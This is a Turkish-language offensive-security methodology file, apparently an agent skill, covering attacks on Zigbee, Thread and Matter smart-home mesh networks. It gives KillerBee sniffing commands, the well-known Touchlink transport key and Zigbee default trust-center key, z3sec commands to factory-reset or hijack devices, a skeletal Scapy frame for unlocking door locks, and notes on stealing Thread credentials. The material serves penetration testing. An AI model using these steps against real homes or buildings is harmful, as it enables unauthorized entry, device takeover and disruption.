---
name: offensive-zigbee-thread-matter
description: "Zigbee, Thread ve Matter örgü (mesh) protokolü saldırı metodolojisi — TI CC2531 / CC2540 / Sonoff Zigbee Dongle E ile IEEE 802.15.4 paket dinleme, KillerBee araç kiti, bilinen taşıma anahtarıyla (transport key) Touchlink devreye alma suistimali, yeniden oynatma/enjeksiyon saldırıları, kapı kilitleri ve aydınlatmalar için Zigbee Küme Kütüphanesi (ZCL) komut suistimali, Thread ağ kimlik bilgisi hırsızlığı, Matter devreye alma zinciri analizi ve 6LoWPAN/IPv6 yönlendirme açıkları. Akıllı ev veya kurumsal IoT örgü ağlarını, Zigbee tabanlı kilitleri ve aydınlatma ağlarını hedeflerken kullanılır."
---

# Zigbee / Thread / Matter Saldırıları

IEEE 802.15.4 tabanlı örgü (mesh) protokolleri çoğu modern akıllı ev ve IoT altyapısının temelini oluşturur. Zigbee yaygın olarak kullanılır ve iyi bilinen anahtar yeniden kullanım zafiyetlerine sahiptir. Thread (IPv6 tabanlı) daha güçlü varsayılanlarla gelir; Matter ise cihaz devreye alma modellerini daha güçlü kriptografiyle birleştirir ancak yine de uygulama seviyesinde açıklar barındırabilir.

## Hızlı İş Akışı

1. Hedef frekansı dinleyin (2.4 GHz bandında 11–26 kanalları)
2. Ağ koordinatörünü (coordinator) ve katılan cihazları belirleyin
3. Zigbee için: bilinen anahtarla Touchlink devreye alma yöntemini deneyin
4. Cihazlar ağa katılırken anahtar değişim trafiğini yakalayın
5. ZCL/ZHA küme komutlarını yeniden oynatın veya doğrudan enjekte edin

---

## Donanım Seçenekleri

| Adaptör | Kullanım Amacı |
|---|---|
| TI CC2531 USB Dongle | Uygun maliyetli, Zigbee2MQTT ve KillerBee uyumlu |
| TI CC2540 / CC2652 | Zigbee + Thread + BLE çoklu protokol desteği |
| Sonoff Zigbee Dongle E (CC2652P) | Modern, yüksek alım güçlü donanım |
| ApiMote | KillerBee geliştirme kartı, çok kanallı |
| HackRF + 802.15.4 Firmware | Düşük seviyeli RF esnekliği |

## Keşif ve Dinleme (Sniffing)

```bash
# KillerBee araç seti
zbstumbler -i 0                 # Zigbee ağlarını keşfet
zbid                            # Koordinatörleri tanımla
zbdump -c 11 -w zigbee.pcap     # 11. kanaldaki trafiği pcap'e kaydet

# Scapy ile özel çerçeve hazırlama
python3
>>> from scapy.contrib.dot15d4 import *
>>> sniff(iface='/dev/ttyACM0', count=50)
```

Wireshark'ta `dot15d4` ve `zbee_nwk` filtreleriyle çerçeve sayaçları, ağ anahtarları ve ZCL komutları incelenebilir.

## Touchlink Devreye Alma Suistimali

Touchlink (Zigbee 3.0 devreye alma protokolü, özellikle akıllı aydınlatmada yaygındır), **herkesçe bilinen sabit bir taşıma anahtarı** kullanır:

```
0x9F559A553B7A6B2C5C4FBB4E84956F3D
```

Tüketici odaklı birçok Zigbee ampulü ve prizi, bu anahtara sahip yakındaki herhangi bir vericiden gelen Touchlink devreye alma komutlarını doğrudan kabul eder:

```bash
# z3sec — Zigbee 3 saldırı araç kiti
git clone https://github.com/IoTsec/Z3sec
python z3sec_inter_pan.py --command "factory_reset_request" --device <addr>
python z3sec_inter_pan.py --command "join_network" --network <PANID>
```

Sonuçlar:
- Hedef cihazları uzaktan fabrika ayarlarına sıfırlama (DoS / toplu kesinti)
- Akıllı ışıkları ve sensörleri meşru ağdan koparıp saldırganın ağına dahil etme
- Cihaz katılımından sonra ağ anahtarlarını okuma

## Ağa Katılım Sırasında Ağ Anahtarını Yakalama

```bash
# Koordinatör ile katılan cihaz arasındaki iletişimi kaydet
zbdump -c <ch> -w join.pcap

# Eski Zigbee 1.x ağları varsayılan trust center bağlantı anahtarını kullanır:
# ZigBeeAlliance09
```

Ağ anahtarı bir kez elde edildikten sonra, o mesh ağındaki tüm veri trafiği Wireshark içinde deşifre edilebilir.

## ZCL / ZHA Küme Komutları ile Cihaz Yönetimi

Zigbee Küme Kütüphanesi (ZCL); açma/kapama, seviye ve kilit kümelerini tanımlar. Ağ anahtarına sahip olunduğunda meşru bir cihaz gibi komut gönderilebilir:

```python
# Bir kapı kilidini açmak için Scapy çerçevesi
from scapy.contrib.dot15d4 import *
from scapy.contrib.zigbee import *

frame = Dot15d4FCS()/Dot15d4Data()/ZigbeeNWK(...)/ZigbeeAppDataPayload(...)/ZCLDoorLock(...)
sendp(frame, iface='/dev/ttyACM0')
```

Bu mekanizma ile yetkisiz kapı açma, ışıkları açıp kapatma veya ağa sahte telemetri enjekte etme testleri gerçekleştirilir.

## Thread ve Matter Özellikleri

- **Thread:** 6LoWPAN (IPv6) ve `PSKc` kimlik doğrulayıcı kullanır. Saldırılar genellikle yetkilendirici cihazların (mobil uygulamalar, Apple Home, Google Nest) belleniminden veya belleğinden `PSKc` çalınmasına odaklanır.
- **Matter:** Cihaz ekleme QR/PIN kodlarının suistimali ve ilk BLE eşleştirmesi sırasındaki MITM zafiyetlerini (bkz. `offensive-bluetooth-ble`) inceler.

---

## Temel Referanslar

- KillerBee: github.com/riverloopsec/killerbee
- Z3sec: github.com/IoTsec/Z3sec
- Thread Şartnamesi: threadgroup.org
- Matter Şartnamesi: csa-iot.org
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
